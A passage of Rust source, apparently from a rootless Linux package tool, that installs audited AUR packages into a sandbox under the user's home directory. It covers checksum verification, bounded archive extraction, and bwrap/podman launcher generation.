//! Rootless Compatibility Isolation Layer (CIL) under `~/.local/share/portadora/`.
//!
//! Zero root privileges, zero `/apps` writes, zero SELinux `default_t` violations,
//! automatically excluded from Btrfs root rollback (`$HOME`), and zero collision with
//! Flatpak or native RPM applications (e.g., Steam, Discord).

use crate::aur::curl_https_bounded;
use crate::elf::{inspect_elf_binary, is_elf_file, query_host_glibc_version, query_host_ldconfig_libs};
use crate::ir::{
    sanitize_single_line, validate_pkg_name, AuditVerdict, BuildSystem, ChecksumKind,
    ElfBinaryReport, InstallStrategy, PackageIr, PortabilityReport, PortadoraRecord,
    PortadoraRegistry, RequestedStrategy,
};
use crate::tar_safe::{
    extract_safe_tar_entries, gunzip_bounded, parse_safe_tar_with_limit, unxz_bounded,
    unzstd_bounded,
};
use anyhow::{bail, Context, Result};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use solar_common::persistence::{atomic_write, open_lock};
use solar_common::sha256::sha256_file;
use solar_common::SolarConfig;
use std::collections::{BTreeMap, HashSet};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;
use walkdir::WalkDir;

pub const ARCH_OCI_FQIN: &str = "docker.io/library/archlinux:latest";
const LIVE_ISO_MIN_RAM_MIB_FOR_OCI: u64 = 8192;
const MAX_SOURCE_DOWNLOAD_BYTES: usize = 512 * 1024 * 1024;

#[derive(Debug, Clone)]
pub struct PortadoraPaths {
    pub root_dir: PathBuf,
    pub apps_dir: PathBuf,
    pub sandboxes_dir: PathBuf,
    pub cache_dir: PathBuf,
    pub registry_path: PathBuf,
    pub lock_path: PathBuf,
    pub bin_dir: PathBuf,
    pub desktop_dir: PathBuf,
}

impl PortadoraPaths {
    /// Resolves user paths dynamically from `$XDG_DATA_HOME` / `$HOME` (zero hardcoded `/home/<user>`).
    pub fn from_env() -> Result<Self> {
        let home = std::env::var_os("HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .ok_or_else(|| anyhow::anyhow!("HOME environment variable is not set"))?;
        let data_home = std::env::var_os("XDG_DATA_HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .unwrap_or_else(|| home.join(".local/share"));
        Ok(Self::from_roots(
            data_home.join("portadora"),
            home.join(".local/bin"),
            data_home.join("applications"),
        ))
    }

    pub fn from_roots(root_dir: PathBuf, bin_dir: PathBuf, desktop_dir: PathBuf) -> Self {
        Self {
            apps_dir: root_dir.join("apps"),
            sandboxes_dir: root_dir.join("sandboxes"),
            cache_dir: root_dir.join("cache"),
            registry_path: root_dir.join("registry.json"),
            lock_path: root_dir.join(".registry.lock"),
            root_dir,
            bin_dir,
            desktop_dir,
        }
    }

    pub fn ensure_dirs(&self) -> Result<()> {
        for d in [
            &self.root_dir,
            &self.apps_dir,
            &self.sandboxes_dir,
            &self.cache_dir,
            &self.bin_dir,
            &self.desktop_dir,
        ] {
            fs::create_dir_all(d)?;
        }
        Ok(())
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DoctorCheck {
    pub name: String,
    pub ok: bool,
    pub detail: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DoctorReport {
    pub overall_ok: bool,
    pub is_live_iso: bool,
    pub mem_available_mib: u64,
    pub root_dir: String,
    pub checks: Vec<DoctorCheck>,
}

pub fn read_mem_available_mib() -> u64 {
    let Ok(txt) = fs::read_to_string("/proc/meminfo") else {
        return 0;
    };
    for line in txt.lines() {
        if let Some(rest) = line.strip_prefix("MemAvailable:") {
            let kb = rest
                .split_whitespace()
                .next()
                .and_then(|s| s.parse::<u64>().ok())
                .unwrap_or(0);
            return kb / 1024;
        }
    }
    0
}

fn current_username() -> String {
    std::env::var("USER")
        .or_else(|_| std::env::var("LOGNAME"))
        .unwrap_or_default()
}

fn has_subid_entry(path: &str, user: &str) -> bool {
    if user.is_empty() {
        return false;
    }
    let Ok(txt) = fs::read_to_string(path) else {
        return false;
    };
    let prefix = format!("{user}:");
    txt.lines().any(|l| l.starts_with(&prefix))
}

/// Runs environment readiness diagnostics (`portadora doctor`).
pub fn run_doctor(paths: &PortadoraPaths) -> DoctorReport {
    let user = current_username();
    let is_live = SolarConfig::is_live_iso_boot();
    let mem_mib = read_mem_available_mib();
    let mut checks = Vec::new();

    for (name, bin) in [
        ("bwrap", "/usr/bin/bwrap"),
        ("podman", "/usr/bin/podman"),
        ("curl", "/usr/bin/curl"),
        ("gzip", "/usr/bin/gzip"),
        ("readelf", "/usr/bin/readelf"),
        ("dnf5", "/usr/bin/dnf5"),
    ] {
        let exists = Path::new(bin).is_file();
        checks.push(DoctorCheck {
            name: name.to_string(),
            ok: exists,
            detail: if exists {
                format!("{bin} ready")
            } else {
                format!("{bin} missing")
            },
        });
    }

    let subuid_ok = has_subid_entry("/etc/subuid", &user);
    let subgid_ok = has_subid_entry("/etc/subgid", &user);
    checks.push(DoctorCheck {
        name: "subuid_subgid".to_string(),
        ok: subuid_ok && subgid_ok,
        detail: if subuid_ok && subgid_ok {
            format!("Subordinate UID/GID ranges active for '{user}'")
        } else {
            format!(
                "Missing /etc/subuid ({subuid_ok}) or /etc/subgid ({subgid_ok}) mapping for '{user}'"
            )
        },
    });

    let userns_val = fs::read_to_string("/proc/sys/user/max_user_namespaces")
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0);
    checks.push(DoctorCheck {
        name: "user_namespaces".to_string(),
        ok: userns_val > 0,
        detail: format!("user.max_user_namespaces={userns_val}"),
    });

    let podman_unshare_ok = Command::new("/usr/bin/podman")
        .args(["unshare", "true"])
        .status()
        .map(|s| s.success())
        .unwrap_or(false);
    checks.push(DoctorCheck {
        name: "podman_rootless_unshare".to_string(),
        ok: podman_unshare_ok,
        detail: if podman_unshare_ok {
            "podman unshare true succeeded".to_string()
        } else {
            "podman unshare unavailable (Strategy A native bwrap still works)".to_string()
        },
    });

    let live_oci_ok = !is_live || mem_mib >= LIVE_ISO_MIN_RAM_MIB_FOR_OCI;
    checks.push(DoctorCheck {
        name: "live_iso_ram_budget".to_string(),
        ok: live_oci_ok,
        detail: if is_live {
            format!(
                "Live ISO active (MemAvailable={} MiB; Arch OCI guard requires >= {} MiB unless --allow-live-ram)",
                mem_mib, LIVE_ISO_MIN_RAM_MIB_FOR_OCI
            )
        } else {
            format!("Installed OS (MemAvailable={} MiB)", mem_mib)
        },
    });

    let overall_ok = checks
        .iter()
        .filter(|c| matches!(c.name.as_str(), "bwrap" | "curl" | "gzip" | "user_namespaces"))
        .all(|c| c.ok);

    DoctorReport {
        overall_ok,
        is_live_iso: is_live,
        mem_available_mib: mem_mib,
        root_dir: paths.root_dir.display().to_string(),
        checks,
    }
}

pub fn load_registry(paths: &PortadoraPaths) -> Result<PortadoraRegistry> {
    if !paths.registry_path.exists() {
        return Ok(PortadoraRegistry {
            schema_version: 1,
            packages: BTreeMap::new(),
        });
    }
    if fs::symlink_metadata(&paths.registry_path)?
        .file_type()
        .is_symlink()
    {
        bail!("Refusing to read symlinked registry.json");
    }
    let raw = fs::read_to_string(&paths.registry_path)?;
    let mut reg: PortadoraRegistry = serde_json::from_str(&raw)?;
    if reg.schema_version == 0 {
        reg.schema_version = 1;
    }
    Ok(reg)
}

pub fn save_registry(paths: &PortadoraPaths, reg: &PortadoraRegistry) -> Result<()> {
    paths.ensure_dirs()?;
    if paths.registry_path.exists()
        && fs::symlink_metadata(&paths.registry_path)?
            .file_type()
            .is_symlink()
    {
        bail!("Refusing to overwrite symlinked registry.json");
    }
    let payload = serde_json::to_vec_pretty(reg)?;
    atomic_write(&paths.registry_path, &payload)?;
    Ok(())
}

/// Verifies a downloaded or local source file against the expected checksum (fail-closed).
pub fn verify_source_checksum(path: &Path, kind: ChecksumKind, expected: &str) -> Result<String> {
    let expected_lower = expected.trim().to_ascii_lowercase();
    let actual = match kind {
        ChecksumKind::Sha256 => sha256_file(path)?,
        ChecksumKind::Sha512 => run_hash_tool("/usr/bin/sha512sum", path)?,
        ChecksumKind::Blake2b => run_hash_tool("/usr/bin/b2sum", path)?,
        ChecksumKind::Sha1 | ChecksumKind::Md5 => {
            bail!("Refused weak checksum algorithm ({kind:?}) during verified install");
        }
        ChecksumKind::Skip | ChecksumKind::Missing => {
            bail!("Refused unverified source (checksum={kind:?}) during install");
        }
    };
    if actual != expected_lower {
        bail!(
            "Checksum mismatch ({kind:?}) for {}: expected {expected_lower}, got {actual}",
            path.display()
        );
    }
    Ok(actual)
}

fn run_hash_tool(tool: &str, path: &Path) -> Result<String> {
    let out = Command::new(tool)
        .arg("--")
        .arg(path)
        .output()
        .with_context(|| format!("failed to run {tool}"))?;
    if !out.status.success() {
        bail!("{tool} failed on {}", path.display());
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let digest = text
        .split_whitespace()
        .next()
        .ok_or_else(|| anyhow::anyhow!("{tool} returned empty output"))?;
    Ok(digest.trim().to_ascii_lowercase())
}

fn shell_single_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Generates a hardened rootless `bwrap` launcher wrapper (zero full `$HOME`, zero raw D-Bus socket).
pub fn generate_bwrap_wrapper_script(
    pkgname: &str,
    target_bin: &Path,
    app_root: &Path,
    data_dir: &Path,
) -> Result<String> {
    validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let bin_q = shell_single_quote(&target_bin.display().to_string());
    let root_q = shell_single_quote(&app_root.display().to_string());
    let cfg_q = shell_single_quote(&data_dir.join("config").display().to_string());
    let share_q = shell_single_quote(&data_dir.join("share").display().to_string());
    let cache_q = shell_single_quote(&data_dir.join("cache").display().to_string());

    Ok(format!(
        r#"#!/bin/bash
# Generated by Portadora CIL (Blaze SolarEvolution 5.10.1) — Isolated Rootless Launcher
set -euo pipefail
APP_ROOT={root_q}
DATA_CFG={cfg_q}
DATA_SHARE={share_q}
DATA_CACHE={cache_q}
TARGET_BIN={bin_q}
mkdir -p "$DATA_CFG" "$DATA_SHARE" "$DATA_CACHE"

BWRAP_ARGS=(
  --unshare-pid
  --unshare-ipc
  --unshare-uts
  --die-with-parent
  --new-session
  --ro-bind /usr /usr
  --symlink usr/lib /lib
  --symlink usr/lib64 /lib64
  --symlink usr/bin /bin
  --symlink usr/sbin /sbin
  --ro-bind-try /etc/alternatives /etc/alternatives
  --ro-bind-try /etc/ld.so.cache /etc/ld.so.cache
  --ro-bind-try /etc/ssl /etc/ssl
  --ro-bind-try /etc/pki /etc/pki
  --ro-bind-try /etc/fonts /etc/fonts
  --ro-bind-try /etc/resolv.conf /etc/resolv.conf
  --proc /proc
  --dev /dev
  --tmpfs /tmp
  --tmpfs /run
  --ro-bind "$APP_ROOT" "$APP_ROOT"
  --bind "$DATA_CFG" /home/portadora/.config
  --bind "$DATA_SHARE" /home/portadora/.local/share
  --bind "$DATA_CACHE" /home/portadora/.cache
  --setenv HOME /home/portadora
  --setenv XDG_CONFIG_HOME /home/portadora/.config
  --setenv XDG_DATA_HOME /home/portadora/.local/share
  --setenv XDG_CACHE_HOME /home/portadora/.cache
  --unsetenv DBUS_SESSION_BUS_ADDRESS
)

if [ -d /dev/dri ]; then
  BWRAP_ARGS+=(--dev-bind /dev/dri /dev/dri)
fi
if [ -n "${{XDG_RUNTIME_DIR:-}}" ] && [ -n "${{WAYLAND_DISPLAY:-}}" ] && [ -S "${{XDG_RUNTIME_DIR}}/${{WAYLAND_DISPLAY}}" ]; then
  BWRAP_ARGS+=(--dir /run/user/portadora --bind "${{XDG_RUNTIME_DIR}}/${{WAYLAND_DISPLAY}}" "/run/user/portadora/${{WAYLAND_DISPLAY}}" --setenv XDG_RUNTIME_DIR /run/user/portadora --setenv WAYLAND_DISPLAY "${{WAYLAND_DISPLAY}}")
  if [ -S "${{XDG_RUNTIME_DIR}}/pipewire-0" ]; then
    BWRAP_ARGS+=(--bind "${{XDG_RUNTIME_DIR}}/pipewire-0" /run/user/portadora/pipewire-0)
  fi
fi

exec /usr/bin/bwrap "${{BWRAP_ARGS[@]}}" -- "$TARGET_BIN" "$@"
"#
    ))
}

/// Generates a safe SELinux-compliant rootless `podman` Arch OCI launcher (NEVER `:Z` on `$HOME` or `$XDG_RUNTIME_DIR`).
pub fn generate_arch_oci_wrapper_script(
    pkgname: &str,
    image_tag: &str,
    exec_cmd: &str,
    sandbox_home: &Path,
) -> Result<String> {
    validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let home_q = shell_single_quote(&sandbox_home.display().to_string());
    let img_q = shell_single_quote(image_tag);
    let cmd_q = shell_single_quote(exec_cmd);

    Ok(format!(
        r#"#!/bin/bash
# Generated by Portadora CIL (Blaze SolarEvolution 5.10.1) — Rootless Arch OCI Launcher
set -euo pipefail
SANDBOX_HOME={home_q}
mkdir -p "$SANDBOX_HOME/.config" "$SANDBOX_HOME/.local/share" "$SANDBOX_HOME/.cache"

PODMAN_ARGS=(
  run --rm -i
  --userns=keep-id
  --security-opt label=disable
  --cap-drop=ALL
  --mount "type=bind,src=$SANDBOX_HOME,dst=/home/portadora,relabel=private"
  -e HOME=/home/portadora
  -e XDG_CONFIG_HOME=/home/portadora/.config
  -e XDG_DATA_HOME=/home/portadora/.local/share
  -e XDG_CACHE_HOME=/home/portadora/.cache
)

if [ -d /dev/dri ]; then
  PODMAN_ARGS+=(--device /dev/dri:/dev/dri)
fi
if [ -n "${{XDG_RUNTIME_DIR:-}}" ] && [ -n "${{WAYLAND_DISPLAY:-}}" ] && [ -S "${{XDG_RUNTIME_DIR}}/${{WAYLAND_DISPLAY}}" ]; then
  PODMAN_ARGS+=(
    --mount "type=bind,src=${{XDG_RUNTIME_DIR}}/${{WAYLAND_DISPLAY}},dst=/run/portadora/${{WAYLAND_DISPLAY}}"
    -e XDG_RUNTIME_DIR=/run/portadora
    -e "WAYLAND_DISPLAY=${{WAYLAND_DISPLAY}}"
  )
  if [ -S "${{XDG_RUNTIME_DIR}}/pipewire-0" ]; then
    PODMAN_ARGS+=(--mount "type=bind,src=${{XDG_RUNTIME_DIR}}/pipewire-0,dst=/run/portadora/pipewire-0")
  fi
fi

exec /usr/bin/podman "${{PODMAN_ARGS[@]}}" {img_q} {cmd_q} "$@"
"#
    ))
}

/// Generates an isolated sanitized `.desktop` entry (`portadora-<pkg>.desktop`).
pub fn generate_isolated_desktop_entry(ir: &PackageIr, launcher_path: &Path) -> Result<String> {
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let name = sanitize_single_line(pkg, 64);
    let comment = if ir.pkgdesc.trim().is_empty() {
        format!("Portadora isolated application ({pkg})")
    } else {
        sanitize_single_line(&ir.pkgdesc, 140)
    };
    let exec_safe = sanitize_single_line(&launcher_path.display().to_string(), 512);
    Ok(format!(
        "[Desktop Entry]\nType=Application\nName={name} (Portadora)\nComment={comment}\nExec={exec_safe}\nIcon=application-x-executable\nTerminal=false\nCategories=Utility;\nStartupWMClass=portadora-{pkg}\nX-Portadora-Package={pkg}\n"
    ))
}

#[derive(Debug, Clone)]
pub struct InstallOptions {
    pub requested_strategy: RequestedStrategy,
    pub allow_needs_review: bool,
    pub allow_live_ram: bool,
    pub local_snapshot_dir: Option<PathBuf>,
}

impl Default for InstallOptions {
    fn default() -> Self {
        Self {
            requested_strategy: RequestedStrategy::Auto,
            allow_needs_review: false,
            allow_live_ram: false,
            local_snapshot_dir: None,
        }
    }
}

/// Installs an audited AUR package into the Rootless CIL (`~/.local/share/portadora/`).
///
/// HARD GATE: Refuses `AuditVerdict::Rejected` unconditionally!
pub fn install_audited_package(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    opts: &InstallOptions,
) -> Result<PortadoraRecord> {
    let pkg = validate_pkg_name(&report.ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let _ver = report
        .ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;

    if report.verdict == AuditVerdict::Rejected || report.security.has_critical_veto {
        bail!(
            "Installation blocked by deterministic Security Engine: '{}' has verdict Rejected ({} critical finding(s))",
            pkg,
            report.security.critical_count
        );
    }
    if report.verdict == AuditVerdict::NeedsReview && !opts.allow_needs_review {
        bail!(
            "Package '{}' is marked NeedsReview (score={}); pass --allow-needs-review after inspecting the audit report",
            pkg,
            report.score
        );
    }

    let chosen_strategy = match opts.requested_strategy {
        RequestedStrategy::Auto => report.recommended_strategy,
        RequestedStrategy::Native => InstallStrategy::NativeIsolated,
        RequestedStrategy::ArchOci => InstallStrategy::ArchOciSandbox,
    };

    paths.ensure_dirs()?;
    let _lock = open_lock(&paths.lock_path)?;

    match chosen_strategy {
        InstallStrategy::NativeIsolated => {
            install_strategy_a_native(paths, report, snapshot_dir)
        }
        InstallStrategy::ArchOciSandbox => {
            install_strategy_b_arch_oci(paths, report, snapshot_dir, opts.allow_live_ram)
        }
        InstallStrategy::Unsupported => {
            bail!("No supported install strategy available for '{pkg}'")
        }
    }
}

fn install_strategy_a_native(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
) -> Result<PortadoraRecord> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;

    // Reject compiled source build systems BEFORE creating any staging/data dirs or downloading sources
    if !ir.build_system.is_declarative_native_candidate() {
        bail!(
            "Strategy A Native Isolated only supports declarative prebuilt binaries/AppImages ({:?} requires --strategy arch-oci or `portadora emit-spec`)",
            ir.build_system
        );
    }

    let ver = ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;
    let app_dir = paths.apps_dir.join(pkg);
    let version_dir = app_dir.join("versions").join(&ver);
    let data_dir = app_dir.join("data");
    let stage_dir = app_dir.join("staging").join(&ver);

    if stage_dir.exists() {
        fs::remove_dir_all(&stage_dir)?;
    }
    fs::create_dir_all(&stage_dir)?;
    fs::create_dir_all(data_dir.join("config"))?;
    fs::create_dir_all(data_dir.join("share"))?;
    fs::create_dir_all(data_dir.join("cache"))?;

    let mut source_hashes = BTreeMap::new();
    let mut fetched_files: Vec<PathBuf> = Vec::new();

    for (idx, src) in ir.sources.iter().enumerate() {
        let local_name = src
            .filename
            .clone()
            .or_else(|| src.uri.rsplit('/').next().map(ToString::to_string))
            .filter(|n| {
                !n.is_empty()
                    && !n.starts_with('.')
                    && !n.contains("..")
                    && !n.contains('/')
                    && !n.contains('\\')
                    && !n.contains('\0')
            })
            .unwrap_or_else(|| format!("source-{idx}"));

        let dest = if src.uri.starts_with("https://") {
            let dl_path = stage_dir.join(&local_name);
            let bytes = curl_https_bounded(&src.uri, MAX_SOURCE_DOWNLOAD_BYTES, 120)?;
            atomic_write(&dl_path, &bytes)?;
            dl_path
        } else if !src.uri.contains("://") {
            // Local file inside snapshot directory (must be a regular non-symlink file inside snapshot_dir!)
            if src.uri.is_empty()
                || src.uri.starts_with('.')
                || src.uri.contains('/')
                || src.uri.contains('\\')
                || src.uri.contains("..")
                || src.uri.contains('\0')
            {
                bail!("Unsafe local source filename in recipe: '{}'", src.uri);
            }
            let cand = snapshot_dir.join(&src.uri);
            let meta = fs::symlink_metadata(&cand).with_context(|| {
                format!("Declared local source file missing: {}", cand.display())
            })?;
            if meta.file_type().is_symlink() || !meta.file_type().is_file() {
                bail!(
                    "Refusing symlink or non-regular local source file in snapshot: {}",
                    cand.display()
                );
            }
            let copy_dest = stage_dir.join(&local_name);
            fs::copy(&cand, &copy_dest)?;
            copy_dest
        } else {
            bail!(
                "Strategy A Native Isolated does not support source URI '{}' (use --strategy arch-oci)",
                src.uri
            );
        };

        let verified_digest = verify_source_checksum(&dest, src.checksum_kind, &src.checksum)?;
        source_hashes.insert(local_name, verified_digest);
        fetched_files.push(dest);
    }

    if version_dir.exists() {
        fs::remove_dir_all(&version_dir)?;
    }
    fs::create_dir_all(&version_dir)?;

    const MAX_NATIVE_TAR_BYTES: usize = 256 * 1024 * 1024;
    const MAX_NATIVE_TAR_ENTRIES: usize = 4096;

    // Extract verified archives (.tar.gz/.tgz/.tar.xz/.txz/.tar.zst/.tar) or copy AppImage/binary payloads cleanly
    for file in &fetched_files {
        let fname = file
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        if fname.ends_with(".tar.gz") || fname.ends_with(".tgz") {
            let gz = fs::read(file)?;
            let tar = gunzip_bounded(&gz, MAX_NATIVE_TAR_BYTES)?;
            let entries = parse_safe_tar_with_limit(&tar, MAX_NATIVE_TAR_BYTES, MAX_NATIVE_TAR_ENTRIES)?;
            extract_safe_tar_entries(&entries, &version_dir)?;
        } else if fname.ends_with(".tar.xz") || fname.ends_with(".txz") {
            let xz = fs::read(file)?;
            let tar = unxz_bounded(&xz, MAX_NATIVE_TAR_BYTES)?;
            let entries = parse_safe_tar_with_limit(&tar, MAX_NATIVE_TAR_BYTES, MAX_NATIVE_TAR_ENTRIES)?;
            extract_safe_tar_entries(&entries, &version_dir)?;
        } else if fname.ends_with(".tar.zst") || fname.ends_with(".tzst") {
            let zst = fs::read(file)?;
            let tar = unzstd_bounded(&zst, MAX_NATIVE_TAR_BYTES)?;
            let entries = parse_safe_tar_with_limit(&tar, MAX_NATIVE_TAR_BYTES, MAX_NATIVE_TAR_ENTRIES)?;
            extract_safe_tar_entries(&entries, &version_dir)?;
        } else if fname.ends_with(".tar") {
            let tar = fs::read(file)?;
            let entries = parse_safe_tar_with_limit(&tar, MAX_NATIVE_TAR_BYTES, MAX_NATIVE_TAR_ENTRIES)?;
            extract_safe_tar_entries(&entries, &version_dir)?;
        } else if fname.ends_with(".zip")
            || fname.ends_with(".deb")
            || fname.ends_with(".rpm")
            || fname.ends_with(".7z")
            || fname.ends_with(".tar.bz2")
        {
            let _ = fs::remove_dir_all(&stage_dir);
            let _ = fs::remove_dir_all(&version_dir);
            bail!(
                "Archive format '{}' is not directly unpacked by Strategy A Native Isolated; retry with --strategy arch-oci",
                fname
            );
        } else {
            let bin_out = version_dir.join("bin");
            fs::create_dir_all(&bin_out)?;
            let target = bin_out.join(file.file_name().unwrap());
            fs::copy(file, &target)?;
            fs::set_permissions(&target, fs::Permissions::from_mode(0o755))?;
        }
    }

    // Discover ELF binaries & bundled libraries inside version_dir deterministically
    let host_libs = query_host_ldconfig_libs();
    let host_glibc = query_host_glibc_version();
    let mut bundled_libs = HashSet::new();
    let mut candidate_bins: Vec<PathBuf> = Vec::new();

    for entry in WalkDir::new(&version_dir).into_iter().flatten() {
        if !entry.file_type().is_file() {
            continue;
        }
        let p = entry.path();
        let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
        if name.contains(".so") {
            bundled_libs.insert(name.to_string());
        } else if is_elf_file(p)
            || ir.build_system == BuildSystem::AppImage
            || p.parent()
                .and_then(|par| par.file_name())
                .is_some_and(|d| d == "bin")
        {
            let _ = fs::set_permissions(p, fs::Permissions::from_mode(0o755));
            candidate_bins.push(p.to_path_buf());
        }
    }

    // Deterministic primary executable ordering: prefer matching pkg/stripped-suffix name, then bin/, then lexicographic
    let base_cmd = pkg
        .strip_suffix("-bin")
        .or_else(|| pkg.strip_suffix("-appimage"))
        .unwrap_or(pkg);
    candidate_bins.sort_by(|a, b| {
        let rank = |p: &Path| -> (u8, usize, String) {
            let fname = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
            let exact = if fname == base_cmd || fname == pkg { 0 } else { 1 };
            let in_bin = if p
                .parent()
                .and_then(|par| par.file_name())
                .is_some_and(|d| d == "bin")
            {
                0
            } else {
                1
            };
            (exact * 2 + in_bin, p.components().count(), p.display().to_string())
        };
        rank(a).cmp(&rank(b))
    });

    if candidate_bins.is_empty() {
        let _ = fs::remove_dir_all(&stage_dir);
        let _ = fs::remove_dir_all(&version_dir);
        bail!(
            "Strategy A Native Isolated found zero runnable executables inside verified sources for '{pkg}' (retry with --strategy arch-oci)"
        );
    }

    let mut elf_reports: Vec<ElfBinaryReport> = Vec::new();
    for bin in &candidate_bins {
        if is_elf_file(bin) {
            if let Ok(rep) = inspect_elf_binary(bin, &host_libs, host_glibc.as_deref(), &bundled_libs) {
                elf_reports.push(rep);
            }
        }
    }
    if let Some(incompat) = elf_reports.iter().find(|r| !r.abi_compatible) {
        let _ = fs::remove_dir_all(&stage_dir);
        let _ = fs::remove_dir_all(&version_dir);
        bail!(
            "ELF Runtime Discovery detected host ABI incompatibility for '{}': {} — retry with --strategy arch-oci",
            incompat.path,
            incompat.notes.join("; ")
        );
    }

    // Atomic `current` symlink switch
    let current_link = app_dir.join("current");
    let tmp_link = app_dir.join(".current.tmp");
    let _ = fs::remove_file(&tmp_link);
    symlink(&version_dir, &tmp_link)?;
    fs::rename(&tmp_link, &current_link)?;

    // Generate hardened bwrap launcher under `~/.local/bin/portadora-<cmd>`
    let mut launchers = Vec::new();
    let mut desktop_files = Vec::new();
    let primary_bin = &candidate_bins[0];
    let rel = primary_bin
        .strip_prefix(&version_dir)
        .unwrap_or(primary_bin);
    let stable_target = current_link.join(rel);
    let launcher_path = paths.bin_dir.join(format!("portadora-{pkg}"));
    let script = generate_bwrap_wrapper_script(pkg, &stable_target, &app_dir, &data_dir)?;
    atomic_write(&launcher_path, script.as_bytes())?;
    fs::set_permissions(&launcher_path, fs::Permissions::from_mode(0o755))?;
    launchers.push(launcher_path.display().to_string());

    let desktop_path = paths.desktop_dir.join(format!("portadora-{pkg}.desktop"));
    let desktop_body = generate_isolated_desktop_entry(ir, &launcher_path)?;
    atomic_write(&desktop_path, desktop_body.as_bytes())?;
    desktop_files.push(desktop_path.display().to_string());

    let _ = fs::remove_dir_all(&stage_dir);

    let record = PortadoraRecord {
        pkgname: pkg.to_string(),
        pkgbase: ir.pkgbase.clone(),
        version: ver,
        strategy: InstallStrategy::NativeIsolated,
        install_root: version_dir.display().to_string(),
        current_link: current_link.display().to_string(),
        data_dir: data_dir.display().to_string(),
        launchers,
        desktop_files,
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        source_hashes,
        portability_score: report.score,
        verdict: report.verdict,
        installed_at: Utc::now().to_rfc3339(),
        oci_image: None,
    };

    let mut reg = load_registry(paths)?;
    reg.packages.insert(pkg.to_string(), record.clone());
    save_registry(paths, &reg)?;
    Ok(record)
}

fn install_strategy_b_arch_oci(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    allow_live_ram: bool,
) -> Result<PortadoraRecord> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let ver = ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;

    if SolarConfig::is_live_iso_boot() && !allow_live_ram {
        let mem = read_mem_available_mib();
        if mem < LIVE_ISO_MIN_RAM_MIB_FOR_OCI {
            bail!(
                "Arch OCI sandbox blocked on Live ISO with {mem} MiB available RAM (< {LIVE_ISO_MIN_RAM_MIB_FOR_OCI} MiB) to protect live desktop; pass --allow-live-ram to override"
            );
        }
    }

    let sandbox_dir = paths.sandboxes_dir.join(pkg);
    fs::create_dir_all(sandbox_dir.join(".config"))?;
    fs::create_dir_all(sandbox_dir.join(".local/share"))?;
    fs::create_dir_all(sandbox_dir.join(".cache"))?;

    let image_tag = format!("localhost/portadora-{pkg}:{}", ver.replace(':', "_"));
    // Fail loudly if makepkg fails (NEVER mask build/signature errors with `|| true`).
    // Use pacman -U as root after unprivileged builder builds the package cleanly.
    let containerfile = format!(
        "FROM {ARCH_OCI_FQIN}\n\
         RUN pacman -Syu --noconfirm --needed base-devel git sudo && useradd -m builder && echo 'builder ALL=(ALL) NOPASSWD: /usr/bin/pacman' > /etc/sudoers.d/builder && chmod 0440 /etc/sudoers.d/builder\n\
         COPY --chown=builder:builder . /build/recipe\n\
         USER builder\n\
         WORKDIR /build/recipe\n\
         RUN makepkg --noconfirm --syncdeps --install\n\
         USER root\n\
         RUN rm -f /etc/sudoers.d/builder && rm -rf /build/recipe\n\
         USER builder\n"
    );

    let build_ctx = paths.cache_dir.join("oci-build").join(pkg);
    if build_ctx.exists() {
        fs::remove_dir_all(&build_ctx)?;
    }
    fs::create_dir_all(&build_ctx)?;
    // Copy full snapshot directory recursively without following symlinks
    for entry in WalkDir::new(snapshot_dir).follow_links(false).into_iter().flatten() {
        if entry.file_type().is_symlink() {
            let _ = fs::remove_dir_all(&build_ctx);
            bail!(
                "Refusing symlink inside AUR snapshot during Arch OCI build: {}",
                entry.path().display()
            );
        }
        if entry.file_type().is_file() {
            let rel = entry.path().strip_prefix(snapshot_dir).unwrap_or(entry.path());
            let dest = build_ctx.join(rel);
            if let Some(p) = dest.parent() {
                fs::create_dir_all(p)?;
            }
            fs::copy(entry.path(), &dest)?;
        }
    }
    atomic_write(&build_ctx.join("Containerfile"), containerfile.as_bytes())?;

    let status = Command::new("/usr/bin/podman")
        .args(["build", "-t", &image_tag, "-f"])
        .arg(build_ctx.join("Containerfile"))
        .arg(&build_ctx)
        .status()
        .context("failed to run /usr/bin/podman build for Arch OCI sandbox")?;
    let _ = fs::remove_dir_all(&build_ctx);

    if !status.success() {
        bail!("Arch OCI podman build failed for '{pkg}' with status {status}");
    }

    // Discover actual installed binary inside the built Arch OCI image via `pacman -Qlq <pkg>`
    let exec_cmd = discover_oci_installed_binary(&image_tag, pkg).ok_or_else(|| {
        let _ = Command::new("/usr/bin/podman").args(["rmi", "-f", &image_tag]).status();
        anyhow::anyhow!(
            "Arch OCI image built for '{pkg}' did not install any executable under /usr/bin/"
        )
    })?;
    let launcher_path = paths.bin_dir.join(format!("portadora-{pkg}"));
    let script = generate_arch_oci_wrapper_script(pkg, &image_tag, &exec_cmd, &sandbox_dir)?;
    atomic_write(&launcher_path, script.as_bytes())?;
